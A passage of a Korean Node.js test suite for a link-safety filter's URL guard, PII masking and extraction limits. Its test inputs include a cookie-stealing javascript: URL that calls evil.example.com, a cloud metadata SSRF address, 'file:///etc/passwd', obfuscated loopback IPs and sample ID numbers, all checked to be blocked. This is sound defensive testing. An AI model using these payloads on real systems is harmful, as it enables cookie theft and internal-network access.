// SYNK Filter 링크 안전 · 본문 미추출 · 개인정보 가림 시험 (WaveC v0.6 4.1 · 4.3 · 6.2절 synk-filter-guard)
// 실행: node --test tests/synk-filter-guard.test.mjs   (네트워크 0)
import test from 'node:test';
import assert from 'node:assert/strict';

import { guardUrl, mergeVerdict, maskBlockedUrl, isGlobalUnicastIp, registrableDomain, shannon, BLOCKED_SCHEMES } from '../experiences/synk-filter/core/url-guard.mjs';
import { extractFeatures } from '../experiences/synk-filter/core/extract.mjs';
import { splitInput, applyMetaResult } from '../experiences/synk-filter/core/intake.mjs';
import { runFilter, storableDecisions } from '../experiences/synk-filter/core/pipeline.mjs';
import { normalizeGoals } from '../experiences/synk-filter/core/intake.mjs';
import { BLOCKED_REASONS, ERROR_TO_REASON, reasonLine } from '../experiences/synk-filter/core/copy.mjs';
import * as pkg from '../packages/synk-pii-rules/index.mjs';
import * as orig from '../desktop/renderer/solio-mentor-model.mjs';

const NOW = Date.parse('2026-12-09T09:00:00+09:00');
const MASK_PATH = '[보안상 가려진 경로]';
const MASK_ADDR = '[보안상 가려진 주소]';
const reason = (u, o) => guardUrl(u, o).reasonCode;
const ok = (u) => { const r = guardUrl(u); assert.equal(r.ok, true, `${u} → ${r.reasonCode}`); return r; };

// ── 1번: 스킴 · 자격 증명 · 포트 ──
test('막는 스킴 8종과 호스트 없는 스킴은 <스킴>://[보안상 가려진 주소]로 가린다', () => {
  assert.deepEqual([...BLOCKED_SCHEMES].sort(), ['about', 'blob', 'chrome', 'data', 'file', 'ftp', 'intent', 'javascript']);
  const cases = { 'javascript:alert(document.cookie)': 'javascript', 'data:text/html;base64,PHNjcmlwdD4=': 'data', 'file:///etc/passwd': 'file', 'blob:https://a.example.com/1234-5678': 'blob', 'about:blank': 'about', 'intent://scan/#Intent;scheme=zxing;end': 'intent' };
  for (const [u, s] of Object.entries(cases)) {
    const r = guardUrl(u);
    assert.equal(r.ok, false);
    assert.equal(r.verdict, 'block');
    assert.equal(r.reasonCode, 'scheme_blocked');
    assert.equal(r.url, `${s}://${MASK_ADDR}`, u);
    assert.ok(!r.url.includes('passwd') && !r.url.includes('cookie'));
  }
  assert.equal(guardUrl('ftp://files.example.com/secret.zip').url, `https://files.example.com/${MASK_PATH}`);
  assert.equal(guardUrl('chrome://settings/passwords').reasonCode, 'scheme_blocked');
  assert.equal(reason('그냥 글자'), 'scheme_blocked');
});

test('http는 화면 입력에서 https로 올리고, 서버(upgradeHttp: false)는 막는다', () => {
  assert.equal(guardUrl('http://news.example.com/a/1').url, 'https://news.example.com/a/1');
  assert.equal(reason('http://news.example.com/a/1', { upgradeHttp: false }), 'scheme_blocked');
});

test('자격 증명이 든 주소는 credentials_in_url, 이름과 비밀번호는 가린 주소에 남지 않는다', () => {
  const r = guardUrl('https://admin:hunter2@intra.example.com/panel');
  assert.equal(r.reasonCode, 'credentials_in_url');
  assert.equal(r.url, `https://intra.example.com/${MASK_PATH}`);
  assert.ok(!r.url.includes('hunter2') && !r.url.includes('admin'));
  assert.equal(reason('https://user@a.example.com/'), 'credentials_in_url');
});

test('443 밖 포트는 port_blocked, :443은 통과', () => {
  for (const u of ['https://a.example.com:8443/x', 'https://a.example.com:22/', 'https://a.example.com:80/', 'https://[2001:db8::1]:8080/']) assert.equal(reason(u), 'port_blocked', u);
  ok('https://a.example.com:443/x');
});

// ── 2번: IP 꼴과 사설 대역 ──
test('8진 · 10진 · 16진 · 짧은 IP 꼴은 nonstandard_ip', () => {
  for (const u of ['https://0177.0.0.1/', 'https://2130706433/', 'https://0x7f000001/', 'https://0x7f.1/', 'https://127.1/', 'https://10.1/']) assert.equal(reason(u), 'nonstandard_ip', u);
});

test('사설 · 루프백 · 링크로컬 · 통신사 공유 · 0.0.0.0/8 · ULA · 사상 IPv6는 private_network', () => {
  const list = ['https://127.0.0.1/', 'https://10.0.0.5/', 'https://172.16.3.4/', 'https://172.31.255.255/', 'https://192.168.1.1/', 'https://169.254.169.254/latest/meta-data/', 'https://100.64.0.1/', 'https://100.127.255.254/', 'https://0.0.0.0/', 'https://0.1.2.3/',
    'https://[::1]/', 'https://[fc00::1]/', 'https://[fd12:3456::1]/', 'https://[fe80::1]/', 'https://[::ffff:127.0.0.1]/', 'https://[::ffff:10.0.0.1]/', 'https://[::]/', 'https://localhost/', 'https://db.internal/', 'https://printer.local/'];
  for (const u of list) assert.equal(reason(u), 'private_network', u);
  ok('https://8.8.8.8/');
  ok('https://172.32.0.1/');
  ok('https://100.128.0.1/');
});

test('isGlobalUnicastIp: 문서 · 다중 전송 · 예약 대역은 전역 아님', () => {
  for (const ip of ['192.0.2.1', '198.51.100.1', '203.0.113.9', '224.0.0.1', '240.0.0.1', '255.255.255.255', '198.18.0.1', '2001:db8::1', 'ff02::1', '::ffff:192.168.0.1']) assert.equal(isGlobalUnicastIp(ip), false, ip);
  for (const ip of ['1.1.1.1', '211.234.10.20', '2606:4700::1111']) assert.equal(isGlobalUnicastIp(ip), true, ip);
});

// ── 3번: 한 번만 쓰는 행동 주소 · 개인정보 · 토큰 ──
test('한 번만 쓰는 행동 주소: 상위 /news/.../unsubscribe, magic-link · magic_link, ?action=unsubscribe', () => {
  for (const u of ['https://mail.example.com/news/2026/unsubscribe', 'https://a.example.com/news/weekly/unsubscribe?u=1', 'https://a.example.com/auth/magic-link/verify', 'https://a.example.com/auth/magic_link', 'https://a.example.com/mail?action=unsubscribe', 'https://a.example.com/account/confirm-email']) {
    assert.equal(reason(u), 'one_shot_action_url', u);
  }
});

test('비공개 공유 경로 토큰(/d/ 28자+, /s/ · /share/ 20자+, /reset/<토큰>)은 막고 공개 커밋 해시는 통과', () => {
  for (const u of ['https://docs.example.com/document/d/1AbCdEfGhIjKlMnOpQrStUvWxYz012345/edit', 'https://drive.example.com/s/Ab3dEf9GhJk2LmN0pQrS', 'https://box.example.com/share/k9XpL2mQ7rT4vB8nC1zW', 'https://a.example.com/reset/Zx81kQ0p9LmNb7Vc']) {
    assert.equal(reason(u), 'url_pii_or_token', u);
  }
  ok('https://github.com/example/repo/commit/0123456789abcdef0123456789abcdef01234567');
  ok('https://github.com/example/repo/tree/0123456789abcdef0123456789abcdef01234567');
});

test('주소 안의 개인정보와 토큰 쿼리는 url_pii_or_token', () => {
  for (const u of ['https://a.example.com/x?email=kim@example.com', 'https://a.example.com/u/kim%40example.com', 'https://a.example.com/x?phone=01012345678', 'https://a.example.com/x?tel=010-1234-5678', 'https://a.example.com/x?token=abc', 'https://a.example.com/x?api_key=1', 'https://a.example.com/x?sig=zz', 'https://a.example.com/x?session=1',
    'https://a.example.com/cb?code=4/abc&state=xyz', 'https://a.example.com/x?code=Q2xhdWRlUm9ja3NBbmRSb2xsczEyMzQ1', 'https://a.example.com/x?ref=aZ3kQ9pL0mX7vB2nC5tR8wY1', 'https://a.example.com/x?rlkey=abc', 'https://a.example.com/x?otp=123456']) {
    assert.equal(reason(u), 'url_pii_or_token', u);
  }
});

test('정상 주소 통과: 종목 code, 유튜브 v · list · pp · t, 기사 숫자 ID, 복합 슬러그 4종', () => {
  ok('https://finance.naver.com/item/main.naver?code=005930');
  ok('https://www.youtube.com/watch?v=abcDEF12345&list=PLx9aZ3kQ9pL0mX7vB2nC5tR8wY&pp=ygUFc3luaw%3D%3D&t=42');
  ok('https://n.news.naver.com/article/001/0015012345');
  for (const slug of ['password-reset-policy-update-2026', 'how-to-unsubscribe-from-newsletters-guide', 'magic-linking-strategy-for-seo', 'session-musicians-interview']) ok(`https://blog.example.com/posts/${slug}`);
  const t = ok('https://news.example.com/a/1?utm_source=x&utm_campaign=y&fbclid=z&id=7');
  assert.equal(t.url, 'https://news.example.com/a/1?id=7');
});

// ── 4번: 주의(caution) ──
test('유사 도메인 · 퓨니코드 · 단축 주소는 막지 않고 caution, mergeVerdict는 무거운 쪽', () => {
  assert.equal(guardUrl('https://kbstarr.com/news').verdict, 'caution');
  assert.equal(guardUrl('https://xn--80ak6aa92e.com/').verdict, 'caution');
  assert.equal(guardUrl('https://bit.ly/3abcDEF').verdict, 'caution');
  assert.equal(guardUrl('https://www.kbstar.com/').verdict, 'safe');
  assert.equal(mergeVerdict('safe', 'caution'), 'caution');
  assert.equal(mergeVerdict(['unknown', 'safe']), 'unknown');
  assert.equal(mergeVerdict('caution', { verdict: 'block' }, 'safe'), 'block');
  assert.equal(registrableDomain('news.hankyung.co.kr'), 'hankyung.co.kr');
  assert.equal(registrableDomain('a.b.example.com'), 'example.com');
  assert.ok(shannon('aZ3kQ9pL0mX7vB2nC5tR8wY1') > 3.8 && shannon('aaaaaaaaaaaaaaaaaaaaaaaa') < 1);
});

// ── 막음 9종 일괄 가림 ──
test('blocked 사유 9종 모두 주소 비밀값이 가려진 채 저장되고 사유 문구 · 오류 코드와 1:1', () => {
  const masked = {
    scheme_blocked: maskBlockedUrl('javascript:fetch("https://evil.example.com?c="+document.cookie)'),
    port_blocked: guardUrl('https://a.example.com:8443/admin?token=s3cr3t').url,
    private_network: guardUrl('https://169.254.169.254/latest/meta-data/iam').url,
    credentials_in_url: guardUrl('https://root:toor@a.example.com/').url,
    nonstandard_ip: guardUrl('https://0x7f000001/secret').url,
    url_pii_or_token: guardUrl('https://a.example.com/x?email=kim@example.com').url,
    one_shot_action_url: guardUrl('https://a.example.com/news/x/unsubscribe?uid=991').url,
    redirect_blocked: maskBlockedUrl('https://short.example.com/r/abc?token=zz'),
    phishing_listed: maskBlockedUrl('https://phish.example.com/login?user=kim'),
  };
  assert.deepEqual(Object.keys(masked).sort(), [...BLOCKED_REASONS].sort());
  for (const [code, u] of Object.entries(masked)) {
    assert.ok(u.endsWith(MASK_PATH) || u.endsWith(MASK_ADDR), `${code}: ${u}`);
    assert.ok(!/token|cookie|toor|kim|uid|secret|meta-data|admin/.test(u), `${code}: ${u}`);
    assert.ok(reasonLine(code), code);
    assert.ok(Object.values(ERROR_TO_REASON).includes(code), code);
  }
});

test('막은 주소는 받기 요청 0회, 결정과 저장값에도 가린 주소만', () => {
  const goals = normalizeGoals([{ text: '구독 전환 높이기', keywords: ['구독'] }], { now: NOW }).goals;
  const raw = ['https://admin:pw@a.example.com/x', 'https://169.254.169.254/latest/meta-data/iam?key=1', 'javascript:alert(1)', 'https://a.example.com:8443/x?token=zz'].join('\n');
  const { items } = splitInput(raw, { now: NOW });
  assert.equal(items.length, 4);
  assert.ok(items.every((i) => i.fetchState === 'blocked' && i.fetchUrl == null));
  const r = runFilter({ items, goals, now: NOW });
  assert.equal(r.result.drawer.blocked.length, 4);
  const json = JSON.stringify(storableDecisions(r.result));
  assert.ok(!/pw@|meta-data|alert|token=/.test(json));
});

// ── 본문 미추출 ──
const article = (body, extra = '') => `<html><head><title>구독 전환 도구 출시</title><meta property="og:site_name" content="에이원 뉴스">${extra}</head><body><article>${body}</article></body></html>`;
const LONG = Array.from({ length: 8 }, (_, i) => `<p>구독 전환 도구가 12월 ${i + 10}일 공개되었고 결제 단계 이탈을 ${i + 20}% 줄였다고 회사가 밝혔다. 담당자는 다음 분기에 기능을 넓힌다고 설명했다.</p>`).join('');

function assertNoBody(x) {
  assert.deepEqual(x.features.factSentences, []);
  assert.equal(x.lede, '');
  assert.equal(x.features.ledeSimHash, null);
  assert.ok(x.features.terms.every((t) => t.zones.length === 1 && t.zones[0] === 'title'), '본문 낱말 0건');
  assert.deepEqual(x.features.signals.sentenceActionTerms.filter((s) => s.coTerms.some((c) => !/구독|전환|도구|출시/.test(c))), []);
  assert.equal(x.bodyUsed, false);
}

test('nosnippet · 유료 장벽 · 250자 미만 외부 단문은 본문을 추출기에 넣지 않는다', () => {
  assertNoBody(extractFeatures({ html: article(LONG, '<meta name="robots" content="nosnippet">'), kind: 'url', now: NOW }));
  assertNoBody(extractFeatures({ html: article(LONG), kind: 'url', fetchState: 'meta_only', now: NOW }));
  assertNoBody(extractFeatures({ html: article(LONG, '<script type="application/ld+json">{"@type":"NewsArticle","isAccessibleForFree":false}</script>'), kind: 'url', now: NOW }));
  assertNoBody(extractFeatures({ html: article('<p>구독 전환 도구가 12월 10일 공개되었다.</p>'), kind: 'url', now: NOW }));
  const full = extractFeatures({ html: article(LONG), kind: 'url', now: NOW });
  assert.equal(full.bodyUsed, true);
  assert.ok(full.features.factSentences.length >= 1 && full.features.factSentences.length <= 3);
  assert.ok(full.features.factSentences.every((s) => s.length <= 60));
});

test('제3자 붙여 넣기 250자 미만 text는 본문 미추출, 내가 쓴 메모 80자 이상은 요약 1~2줄', () => {
  const memo = '다음 주 화요일 12월 15일까지 결제 화면 시안 2종을 만들고 구독 전환 수치를 비교한다. 팀 회의는 수요일에 열고 결과는 금요일 오전에 함께 정리해 모두에게 공유한다. 반응이 좋으면 다음 달부터 바로 적용한다.';
  const theirs = extractFeatures({ text: memo, kind: 'text', thirdParty: true, now: NOW });
  assert.deepEqual(theirs.features.factSentences, []);
  assert.equal(theirs.lede, '');
  const mine = extractFeatures({ text: memo, kind: 'text', thirdParty: false, now: NOW });
  assert.ok(mine.features.factSentences.length >= 1 && mine.features.factSentences.length <= 2);
});

test('lede ≤ min(160자, 원문 15%) 상한', () => {
  const x = extractFeatures({ html: article(LONG), kind: 'url', now: NOW });
  const chars = x.features.stats.chars;
  assert.ok(x.lede.length > 0);
  assert.ok(x.lede.length <= Math.min(160, Math.floor(chars * 0.15)), `${x.lede.length} / ${chars}`);
  const huge = extractFeatures({ html: article(LONG + LONG + LONG + LONG, `<meta property="og:description" content="${'가나다라마바사 '.repeat(60)}">`), kind: 'url', now: NOW });
  assert.ok(huge.lede.length <= 160);
});

test('firstPos 미포함, 낱말 상위 120개, 사실 발췌는 원문 15% 이내', () => {
  const words = Array.from({ length: 300 }, (_, i) => `낱말${String.fromCharCode(0xac00 + i)}`).join(' ');
  const x = extractFeatures({ html: article(`${LONG}<p>${words}</p>`), kind: 'url', now: NOW });
  assert.ok(x.features.terms.length <= 120);
  assert.ok(x.features.terms.every((t) => !('firstPos' in t)));
  assert.ok(x.features.factSentences.join('').length <= Math.floor(x.features.stats.chars * 0.15));
  assert.ok(!JSON.stringify(x).includes('firstPos'));
});

test('lede · title · siteName의 개인정보를 가리고 신원 번호가 있으면 sensitive_raw', () => {
  const html = `<html><head><title>김 담당 010-2345-6789 연락 안내</title><meta property="og:site_name" content="문의 help@example.com"></head><body><article>${LONG}<p>신청자 주민등록번호 900101-1234567 확인 절차가 바뀌었다고 안내했다.</p></article></body></html>`;
  const x = extractFeatures({ html, kind: 'url', now: NOW });
  assert.ok(!x.title.includes('010-2345-6789') && /\[연락처 1\]/.test(x.title));
  assert.ok(!x.siteName.includes('help@example.com'));
  assert.equal(x.sensitivity, 'sensitive_raw');
  assert.ok(!JSON.stringify(x).includes('900101-1234567'));
  assert.ok(!JSON.stringify(x).includes('010-2345-6789'));
  const it = applyMetaResult(splitInput('https://a.example.com/n/1', { now: NOW }).items[0], { ...x, fetchState: 'ok' });
  assert.equal(it.sensitivity, 'sensitive_raw');
});

test('유튜브는 oEmbed 제목과 채널명만, 본문 · 설명 · 사실 0건', () => {
  const x = extractFeatures({ kind: 'youtube', meta: { title: '구독 전환 강의 1편', siteName: '에이원 채널' }, html: article(LONG), now: NOW });
  assert.equal(x.title, '구독 전환 강의 1편');
  assert.equal(x.siteName, '에이원 채널');
  assertNoBody(x);
});

// ── 공용 개인정보 규칙 ──
const PII_CASES = [
  '김민수 매니저 010-1234-5678로 연락 주세요.', '메일은 kim.ms@example.co.kr 입니다.', '주민등록번호 900101-1234567 확인', '외국인등록번호 900101-5234567 제출', '사업자등록번호 123-45-67890 첨부',
  '국민은행 계좌 123456-01-234567로 입금', '서울특별시 강남구 테헤란로 123 4층', '(주)에이원테크 박영희 대표와 미팅', '고객사 삼성전자 담당 이철수 과장', '전화 02-123-4567, 팩스 02-765-4321',
  '+82 10 9876 5432 해외 번호', '연락처 없는 평범한 문장입니다.', '2026년 12월 9일 회의록 정리', 'AI 영상 저작권 표시 의무 시행', '부산광역시 해운대구 센텀로 99',
  '홍길동님 생일 1990.01.01', 'help@synk.example 으로 문의', '주민번호 9001011234567 붙여 쓴 경우', '카드 1234-5678-9012-3456 결제', '010.2222.3333 점 구분 번호',
];

test('packages/synk-pii-rules ↔ solio-mentor-model.mjs 9종 규칙 동등성 20건 100% 일치', () => {
  assert.equal(PII_CASES.length, 20);
  let same = 0;
  for (const text of PII_CASES) {
    const a = JSON.stringify(pkg.anonymize({ text }));
    const b = JSON.stringify(orig.anonymize({ text }));
    if (a === b) same += 1;
    else assert.equal(a, b, text);
  }
  assert.equal(same, 20);
});

test('maskFilterText: 사람이 읽는 꼬리표, 신원 번호만 sensitive_raw, 평문 신원 번호 판정', () => {
  const r = pkg.maskFilterText('김민수 010-1234-5678, kim@example.com');
  assert.ok(/\[연락처 1\]/.test(r.text) && !r.text.includes('010-1234-5678') && !r.text.includes('kim@example.com'));
  assert.equal(r.hasIdNumber, false);
  assert.equal(r.sensitivity, null);
  const id = pkg.maskFilterText('주민등록번호 900101-1234567');
  assert.equal(id.hasIdNumber, true);
  assert.equal(id.sensitivity, 'sensitive_raw');
  assert.ok(!id.text.includes('900101-1234567'));
  assert.equal(pkg.hasPlainIdNumber('900101-1234567'), true);
  assert.equal(pkg.hasPlainIdNumber('주문번호 2026-1209-0001'), false);
});

// ═══════════════════════════════════════════════════════════════════
// C5 · 1차 프로덕션 수정 회귀(R1-*): 실제 초과 입력으로 절단 · 차단을 확인한다
// ═══════════════════════════════════════════════════════════════════
import { BRIEF, buildCard, canRefineCard, canRefineGoal, buildRefinePayload, factLockCard, verifyRefined, numbersOf, slicePreservingNonces } from '../experiences/synk-filter/core/brief-script.mjs';
import { nounsOf, COTERM_CAP, isHighRisk } from '../experiences/synk-filter/core/extract.mjs';
import { sourceKeyOf, INTAKE_LIMITS } from '../experiences/synk-filter/core/intake.mjs';
import { createStorage, createReporter, bundleKey, STORE, emptyBundle, REPORT_CODES } from '../experiences/synk-filter/core/storage.mjs';
import { METRIC_CODES } from '../experiences/synk-filter/server/metrics-endpoint.mjs';
import { dayKeyOf } from '../experiences/synk-filter/core/budget.mjs';

const RF_GOAL = { goalId: 'g1', text: '솔리오 구독 전환 높이기', sensitivity: 'daily_taste', thirdParty: false };
const rfCard = (extra = {}) => ({ cardId: 'cd_000000000001', itemId: 'it_000000000001', goalId: 'g1', kind: 'opportunity', title: '구독 결제 화면 개편 소식', siteName: '에이원 뉴스', facts: ['결제 이탈이 12% 줄었습니다.'], sensitivity: 'daily_taste', goalSensitivity: 'daily_taste', thirdParty: false, ...extra });
/** 서버 관문(validatePayload)과 같은 카드 글자 셈 */
const cardSize = (c) => c.sid.length + c.kind.length + c.sensitivity.length + c.goalName.length + c.title.length + c.siteName.length + c.facts.join('').length;
const seq = (seed) => { let s = seed; return () => { s = (s * 9301 + 49297) % 233280; return s / 233280; }; };

test('C5: 600자 이상 긴 카드 3장은 카드당 450자 · 합계 1,350자 안으로 잘리고 넌스 · 주소는 깨지지 않는다', () => {
  const longTitle = `구독 전환 ${'결제 화면 개편 사례 '.repeat(60)} https://evil.example.com/x?token=zz [연락처 1] 끝`;
  const longSite = `에이원 ${'뉴스 '.repeat(300)}`;
  const longFact = (n) => `${n}번째 사실 ${'이용자 반응이 좋아졌습니다 '.repeat(40)}`;
  const cards = [1, 2, 3].map((i) => rfCard({ cardId: `cd_00000000000${i}`, itemId: `it_00000000000${i}`, title: longTitle, siteName: longSite, facts: [longFact(1), longFact(2)] }));
  for (const c of cards) assert.ok(c.title.length >= 600 && c.siteName.length >= 600 && c.facts.join('').length >= 600, '입력이 실제로 600자를 넘는다');
  const r = buildRefinePayload({ cards, goals: [RF_GOAL], rng: seq(7) });
  assert.match(r.payload.idempotencyKey, /^rf_[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/);
  assert.equal(r.payload.cards.length, 3);
  let total = 0;
  for (const c of r.payload.cards) {
    const size = cardSize(c);
    assert.ok(size <= BRIEF.CARD_CHARS, `카드 ${c.sid} ${size}자 > 450`);
    assert.ok(c.title.length <= 160 && c.siteName.length <= 40, `${c.title.length} / ${c.siteName.length}`);
    assert.ok(!/https?:|evil\.example|token=/.test(JSON.stringify(c)), '주소는 꾸러미에 없다');
    assert.ok(!('url' in c) && !('sourceUrl' in c));
    for (const f of [c.goalName, c.title, c.siteName, ...c.facts]) assert.ok(!/⟪[^⟫]*$/.test(f), `넌스 조각: ${f.slice(-20)}`);
    total += size;
  }
  assert.equal(r.chars, total);
  assert.ok(total <= BRIEF.TOTAL_CHARS, `합계 ${total}`);
  // 사실 줄을 덜어 내는 쪽으로 맞췄다(원문 2줄 × 600자 이상이 그대로 가지 않는다)
  assert.ok(r.payload.cards.every((c) => c.facts.join('').length < 600));
});

test('C5: 카드마다 450자 가까이 채운 4장(원문 합계 2,000자 이상)도 3장까지만, 사실 줄을 덜어 합계 1,350자 이하', () => {
  const big = (i) => rfCard({ cardId: `cd_00000000000${i}`, title: `${'긴제목'.repeat(60)}`, siteName: '사'.repeat(80), facts: ['가'.repeat(200), '나'.repeat(200)] });
  assert.ok([1, 2, 3, 4].reduce((n, i) => n + big(i).title.length + big(i).siteName.length + big(i).facts.join('').length, 0) > 2000);
  const r = buildRefinePayload({ cards: [big(1), big(2), big(3), big(4)], goals: [RF_GOAL], rng: seq(3) });
  assert.equal(r.payload.cards.length, 3);
  assert.ok(r.payload.cards.every((c) => c.facts.length === 1 && cardSize(c) > 400), '한 줄을 덜어 450자 바로 아래까지 채운다');
  assert.ok(r.payload.cards.length <= 3, '최대 3장');
  assert.ok(r.payload.cards.every((c) => cardSize(c) <= BRIEF.CARD_CHARS));
  assert.ok(r.payload.cards.reduce((n, c) => n + cardSize(c), 0) <= BRIEF.TOTAL_CHARS);
  assert.ok(r.payload.cards.length + r.skipped.length <= 3, '넷째 카드는 보지도 않는다');
});

test('C5: 사실은 처음부터 2개까지만 싣고, 목표 이름이 아주 길어도 카드당 450자 상한을 지킨다', () => {
  const many = buildRefinePayload({ cards: [rfCard({ facts: ['가', '나', '다', '라'] })], goals: [RF_GOAL], rng: seq(11) });
  assert.deepEqual(many.payload.cards[0].facts, ['가', '나'], '사실 최대 2개(서버 관문 상한)');
  // 앞 단 상한(40자)을 우회한 낡은 · 비정상 목표 글: 사실을 비우고 제목 · 사이트를 줄여도 넘치는 경우
  const longGoal = { ...RF_GOAL, text: '구독 전환 목표 '.repeat(80) };
  assert.ok(longGoal.text.length > BRIEF.CARD_CHARS);
  const r = buildRefinePayload({ cards: [rfCard({ title: '긴 제목 '.repeat(40), siteName: '사'.repeat(60), facts: ['가'.repeat(100), '나'.repeat(100), '다'.repeat(100)] })], goals: [longGoal], rng: seq(12) });
  assert.equal(r.payload.cards.length, 1);
  const c = r.payload.cards[0];
  assert.ok(cardSize(c) <= BRIEF.CARD_CHARS, `카드 ${cardSize(c)}자 > 450`);
  assert.ok(c.goalName.length > 0 && c.goalName.length < longGoal.text.length, '목표 이름도 줄였다');
  assert.ok(!/⟪[^⟫]*$/.test(c.goalName), '넌스 조각 없음');
  assert.equal(r.chars, cardSize(c));
});

test('C5: 목표 글은 입력 단계에서 2~40자, 600자 목표는 VALUE로 거절(꾸러미 goalName이 450자를 넘지 못하게 하는 앞 단 상한)', () => {
  assert.deepEqual(INTAKE_LIMITS.goalText, [2, 40]);
  const r = normalizeGoals([{ text: '구독 전환 '.repeat(120) }], { now: NOW });
  assert.equal(r.error, 'VALUE');
  assert.deepEqual(r.goals, []);
});

test('C5: sensitive_raw · sensitive_derived 목표와 카드는 아무리 길어도 꾸러미에 0자', () => {
  const long = { title: '건강 검진 '.repeat(150), facts: ['진료 기록 '.repeat(100)] };
  const cases = [
    [rfCard({ ...long, sensitivity: 'sensitive_raw' }), RF_GOAL],
    [rfCard({ ...long, sensitivity: 'sensitive_derived' }), RF_GOAL],
    [rfCard({ ...long, goalSensitivity: 'sensitive_raw' }), RF_GOAL],
    [rfCard({ ...long, goalSensitivity: 'sensitive_derived' }), RF_GOAL],
    [rfCard(long), { ...RF_GOAL, sensitivity: 'sensitive_raw' }],
    [rfCard(long), { ...RF_GOAL, sensitivity: 'sensitive_derived' }],
  ];
  for (const [i, [card, goal]] of cases.entries()) {
    assert.equal(canRefineCard(card, goal), false, `case ${i}`);
    const r = buildRefinePayload({ cards: [card], goals: [goal], rng: seq(i + 1) });
    assert.deepEqual(r.payload.cards, [], `case ${i}`);
    assert.equal(r.chars, 0);
    assert.deepEqual(r.skipped, [{ cardId: card.cardId, code: 'SENSITIVE_BLOCKED' }]);
    assert.ok(!JSON.stringify(r.payload).includes('건강') && !JSON.stringify(r.payload).includes('진료'));
    assert.deepEqual(r.restore, {});
  }
  // 섞여 있으면 민감 카드만 빠지고 일상 카드는 그대로 간다
  const mix = buildRefinePayload({ cards: [rfCard({ cardId: 'cd_a', sensitivity: 'sensitive_derived' }), rfCard({ cardId: 'cd_b' })], goals: [RF_GOAL], rng: seq(9) });
  assert.deepEqual(mix.payload.cards.map((c) => c.sid), ['cd_b']);
});

test('C5: 고유 낱말 50개 이상인 한 문장도 coTerms는 32개로 잘린다', () => {
  const words = Array.from({ length: 60 }, (_, i) => `${String.fromCharCode(0xb098 + i * 28)}빛`);
  const sentence = `${words.join(' ')} 기능을 새로 출시했다.`;
  assert.ok(nounsOf(sentence).length >= 50, `고유 낱말 ${nounsOf(sentence).length}개`);
  const memo = `${sentence}\n다음 주에 결과를 함께 정리해 팀에 공유한다.`;
  const x = extractFeatures({ text: memo, kind: 'text', thirdParty: false, now: NOW });
  const sat = x.features.signals.sentenceActionTerms;
  assert.ok(sat.length >= 1, '행동 문장이 잡힌다');
  assert.equal(COTERM_CAP, 32);
  for (const s of sat) assert.ok(s.coTerms.length <= 32, `coTerms ${s.coTerms.length}`);
  assert.equal(Math.max(...sat.map((s) => s.coTerms.length)), 32, '실제로 초과 입력이 32에서 잘렸다');
  // 같은 문장이 URL 기사 본문에 들어가도 같다
  const y = extractFeatures({ html: article(`${LONG}<p>${sentence}</p>`), kind: 'url', now: NOW });
  assert.ok(y.features.signals.sentenceActionTerms.every((s) => s.coTerms.length <= 32));
  assert.ok(y.features.signals.sentenceActionTerms.some((s) => s.coTerms.length === 32));
});

// ── R1: canRefineCard · buildRefinePayload ──
test('R1-refine: sensitive_derived 목표는 canRefineGoal · canRefineCard 모두 거절', () => {
  const g = { ...RF_GOAL, sensitivity: 'sensitive_derived' };
  assert.equal(canRefineGoal(g), false);
  assert.equal(canRefineCard(rfCard(), g), false);
  assert.equal(canRefineCard(rfCard({ goalSensitivity: 'sensitive_derived' })), false);
  assert.equal(canRefineCard(rfCard(), RF_GOAL), true);
  assert.equal(canRefineGoal(null), false);
  assert.equal(canRefineCard(null), false);
});

test('R1-refine: 카드를 만든 뒤 목표가 민감 · 제3자로 바뀌면 낡은 카드 표시와 무관하게 보내지 않는다', () => {
  const decision = { itemId: 'it_000000000001', goalId: 'g1', kind: 'opportunity', title: '구독 결제 개편', siteName: '에이원', url: 'https://news.example.com/a/1', cardPreview: { facts: ['결제 이탈이 12% 줄었습니다.'] }, sensitivity: 'daily_taste', thirdParty: false };
  const card = buildCard(decision, { goals: [RF_GOAL] });
  assert.equal(card.goalSensitivity, 'daily_taste');
  assert.equal(card.thirdParty, false);
  assert.equal(buildRefinePayload({ cards: [card], goals: [RF_GOAL], rng: seq(1) }).payload.cards.length, 1);
  for (const changed of [{ sensitivity: 'sensitive_derived' }, { sensitivity: 'sensitive_raw' }, { sensitive: true }, { thirdParty: true }, { sensitivity: 'work_strength' }]) {
    const r = buildRefinePayload({ cards: [card], goals: [{ ...RF_GOAL, ...changed }], rng: seq(2) });
    assert.deepEqual(r.payload.cards, [], JSON.stringify(changed));
    assert.equal(r.skipped[0].code, 'SENSITIVE_BLOCKED');
  }
  // 목표가 지워졌어도 보내지 않는다
  assert.deepEqual(buildRefinePayload({ cards: [card], goals: [{ ...RF_GOAL, goalId: 'g2' }], rng: seq(3) }).payload.cards, []);
});

// ── R1: Fact-Lock ──
const FL_SENT = { sid: 'cd_1', kind: 'opportunity', goalName: '솔리오 구독 전환 높이기', title: '구독 지원금 1,500,000원, 이용자 10달러 할인', siteName: '에이원', facts: ['이용자가 5% 증가했습니다.', '지원금은 서울시 예산입니다.'], sensitivity: 'daily_taste', thirdParty: false };
const FL_WHY = '솔리오 구독 전환 높이기에 바로 쓸 수 있는 소식입니다.';
const fl = (facts, sent = FL_SENT, why = FL_WHY) => factLockCard(sent, { sid: sent.sid, why, facts });

test('R1-factlock: 복수 쉼표 1,500,000원 ↔ 150만 원은 같은 금액(양방향 통과), 자릿수 변조는 number', () => {
  assert.deepEqual([...numbersOf('1,500,000원')], [...numbersOf('150만 원')]);
  assert.deepEqual([...numbersOf('12,345,678명')], ['12345678:명']);
  assert.equal(fl(['지원금은 150만 원입니다.']).ok, true);
  assert.equal(fl(['지원금은 1,500,000원입니다.']).ok, true);
  const rev = { ...FL_SENT, title: '구독 지원금 150만 원', facts: [] };
  assert.equal(fl(['지원금은 1,500,000원입니다.'], rev).ok, true);
  assert.equal(fl(['지원금은 15,000,000원입니다.']).reason, 'number');
  assert.equal(fl(['지원금은 1,500원입니다.']).reason, 'number');
  assert.equal(fl(['지원금은 15만 원입니다.']).reason, 'number');
});

test('R1-factlock: 통화 · 부호 변조(10달러 ↔ 10원, -5% ↔ 5%)는 양방향 모두 number', () => {
  assert.equal(fl(['이용자 10달러 할인입니다.']).ok, true);
  assert.equal(fl(['이용자 10원 할인입니다.']).reason, 'number');
  const won = { ...FL_SENT, title: '이용자 10원 할인', facts: [] };
  assert.equal(fl(['이용자 10달러 할인입니다.'], won).reason, 'number');
